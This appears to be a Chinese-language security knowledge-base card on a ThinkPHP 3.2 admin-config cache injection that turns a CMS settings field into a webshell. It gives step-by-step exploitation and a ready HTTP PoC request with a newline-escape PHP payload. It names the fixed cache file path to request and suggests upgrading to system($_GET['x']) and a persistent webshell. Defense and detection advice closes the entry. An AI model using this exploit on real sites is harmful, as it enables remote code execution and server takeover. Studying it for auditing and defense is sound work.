---
id: web-php-framework-thinkphp32-config-cache-admin-setting-webshell
title: ThinkPHP 3.2 配置缓存 getshell：后台配置项存库后由 S('DB_CONFIG_DATA') 写入 Runtime/Temp 缓存文件，换行逃逸注释注入 PHP
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-config-cache-comment-escape-webshell
tags:
- web
- php
- thinkphp
- framework
- cache
- config
- webshell
- comment-escape
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
affected_versions: ThinkPHP 3.2.2（原文标注，LFCMS 使用版本）
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T22:58:10+08:00'
  notes: 已对照原文全文与图11/12/14/15核对：ConfigController::save 的 foreach+implode+setField 与 S("DB_CONFIG_DATA",null)（图11）、HomeController::_initialize 的 S() 读缓存/config_lists/S() 写缓存（图12）、后台提交 config[USER_SIGN_2]=%0Aphpinfo();//（图14）、缓存路径 Application/Runtime/Temp/95a1fe934b68ebfee8468bf0bc4f0000.php 且 md5(DB_CONFIG_DATA) 经计算吻合、页面回显 PHP Version 5.5.9（图15）均一致。affected_versions 原文明确为 ThinkPHP 3.2.2，保留。未验证点：未搭建 LFCMS 复现；缓存文件具体注释格式为按 TP3.2 S() 机制说明，原文仅截图 phpinfo 结果。与 fs-cache/cache-option 卡场景不同，独立保留。
url: /docs/web/php/framework/web-php-framework-thinkphp32-config-cache-admin-setting-webshell/
draft: false
kb_aliases:
- LFCMS getshell
- DB_CONFIG_DATA 缓存写马
- ThinkPHP 配置缓存 webshell
- S() 缓存注释换行逃逸
- 后台配置项 getshell
---

## 一句话结论

采用 ThinkPHP 3.2 的 CMS 把后台配置项原样存库，前台 `HomeController::_initialize()` 在 `S('DB_CONFIG_DATA')` 为空时把全部配置交给 `S()` 写进 `Application/Runtime/Temp/<md5('DB_CONFIG_DATA')>.php`；缓存在 `<?php //...` 注释行里序列化保存，只要某个配置值以换行开头并在行尾加 `//`（如 `%0Aphpinfo();//`），换行就能让 PHP 语句跳出注释、`//` 再把尾部序列化数据注释掉，直接请求该缓存文件即执行——后台配置能力因此升级为 webshell。

## 原理

- **配置落库无过滤**：后台 `ConfigController::save($config)` 遍历提交的 `config[name]=value`，数组值用 `implode(',', ...)` 拼接后统一 `$Config->where(['name'=>$name])->setField('value',$value)` 存入配置表，整个过程没有内容过滤；保存后调用 `S('DB_CONFIG_DATA', null)` 清空旧缓存。
- **前台自动生成配置缓存**：`HomeController::_initialize()` 执行 `$config = S('DB_CONFIG_DATA'); if(!$config){ $config = config_lists(); S('DB_CONFIG_DATA',$config); } C($config);`——缓存不存在时从数据库读出全部配置，再用 `S()` 写文件缓存。
- **TP3.2 S() 缓存文件格式**：File 驱动把缓存写到 `TEMP_PATH . md5($name) . '.php'`（默认 `Application/Runtime/Temp/`），内容形如：
  ```php
  <?php
  //000000000000a:1:{s:12:"USER_SIGN_2";s:13:"<值>";}
  ?>
  ```
  序列化数据整体位于 `//` 单行注释之后，正常配置值里的 `<?php ... ?>` 会被注释吞掉，无法执行。
- **换行逃逸注释**：配置值设为 `\nphpinfo();//`（HTTP 里写 `%0Aphpinfo();//`）后，序列化串变成 `s:13:"<换行>phpinfo();//"`；换行让 `phpinfo();` 落到注释行之外成为可执行语句，值末尾的 `//` 把后续的 `";}` 与残留 serialize 数据注释掉，缓存文件语法保持成立。
- **缓存文件即 webshell**：ThinkPHP 默认部署把 `Application/Runtime` 放在 Web 根下，缓存文件扩展名固定 `.php`，Web 服务器按 PHP 解析；文件名是固定可算的 `md5('DB_CONFIG_DATA')`（原文为 `95a1fe934b68ebfee8468bf0bc4f0000.php`），无需目录遍历或猜测。
- **触发时序**：保存配置时旧缓存被 `S(...,null)` 删除，下一次前台请求重新生成包含恶意值的缓存文件，之后直接访问缓存路径即执行。

## 触发条件

- 应用基于 ThinkPHP 3.2（原文 LFCMS 使用 3.2.2），存在“后台配置 → `S('DB_CONFIG_DATA')` 缓存 → 前台 `config_lists()` 回填”的写法。
- 攻击者拥有后台配置权限（弱口令/越权/CSRF 均可），配置值未做内容过滤。
- `Application/Runtime/Temp/` 位于 Web 可访问路径，服务器对 `.php` 正常解析。
- 缓存键固定为 `DB_CONFIG_DATA` 或可从源码/文件名规律推导。

## 利用步骤

1. 登录后台，进入“系统设置 → 用户配置”等会提交配置项的表单，抓保存请求（如 `POST /admin.php?s=/Config/save.html`）。
2. 在任意字符串配置项中填入 `%0Aphpinfo();//`（换行 + PHP 语句 + `//`），其余配置保持原值一并提交，使 `ConfigController::save` 写库并清空配置缓存。
3. 访问前台任意页面触发 `_initialize()`：`S('DB_CONFIG_DATA')` 为空 → `config_lists()` 读库 → `S('DB_CONFIG_DATA',$config)` 生成缓存文件。
4. 计算/获取缓存文件名 `md5('DB_CONFIG_DATA')`，请求 `Application/Runtime/Temp/<md5>.php`，PHP 代码执行。
5. 将 `phpinfo()` 换成一句话或 `system($_GET['x'])` 验证命令执行，后可升级为持久 webshell。

## PoC

```http
POST /admin.php?s=/Config/save.html HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
Content-Type: application/x-www-form-urlencoded

config[USER_ALLOW_REGISTER]=1&config[USER_ALLOW_SIGN]=1&config[USER_SIGN_1]=999999&config[USER_SIGN_2]=%0Aphpinfo();//&config[USER_SIGN_3]=40
```

```text
# 保存后访问前台触发缓存生成，再请求固定文件名：
GET /Application/Runtime/Temp/95a1fe934b68ebfee8468bf0bc4f0000.php
→ 返回 phpinfo 页面（原文 PHP 5.5.9），说明配置值中的 PHP 已执行
```

## 变体与关联

- 变体：缓存键不一定是 `DB_CONFIG_DATA`，审计时搜 `S('` 的调用与 `config_lists()` 之类“读全量配置再缓存”的逻辑，按 `md5(键名)` 计算缓存路径。
- 变体：配置值无换行限制但长度/字符受限时，可用其它能逃出注释的字符或拆成多个配置项拼接（序列化数组顺序固定，可通过值内容组合跨项拼接）。
- 同族：[[web-php-framework-thinkphp32-fs-cache-php-webshell]]（F()/S() 缓存写 PHP 文件与换行逃逸注释的通用原语；本卡区别在数据源是后台配置、由前台自动生成配置缓存，属“后台配置→自动缓存”链路）。
- 同族：[[web-php-framework-thinkphp32-cache-option-template-cache-include-rce]]（options 污染 S() 写模板缓存再 include 的另一路径）。
- 关联：[[web-php-taocms-category-cache-array-include-getshell]]（CMS 缓存数组被 include 执行）。
- 关联：[[web-php-rce-wp-super-cache-cache-path-config-injection]]（配置项影响缓存文件内容/路径的同类思路）。

## 检测与防御

- 防御：配置值保存前按预期类型做白名单校验；不要把未过滤配置值写入可执行 `.php` 缓存，缓存逻辑使用 JSON/数组导出而非 `serialize` 字符串拼 PHP 文件。
- 防御：`Application/Runtime` 移出 Web 根，或在 Web 服务器禁止访问 Runtime 目录；缓存文件扩展名不用 `.php`（如 `.php.txt` 并禁止解析）。
- 防御：后台配置操作加 CSRF token 与二次认证，降低弱口令/CSRF 直达配置的风险。
- 检测：后台配置值中出现换行、`<?php`、`?>`、`//` 等异常字符；`Application/Runtime/Temp/` 下缓存文件内容包含可执行语句；直接访问 Runtime 下 `.php` 文件的请求（正常业务不会直接请求缓存文件）。
- 检测：比对配置变更记录与前台缓存生成时间；对 `md5('DB_CONFIG_DATA')` 等固定名缓存文件的访问做告警。
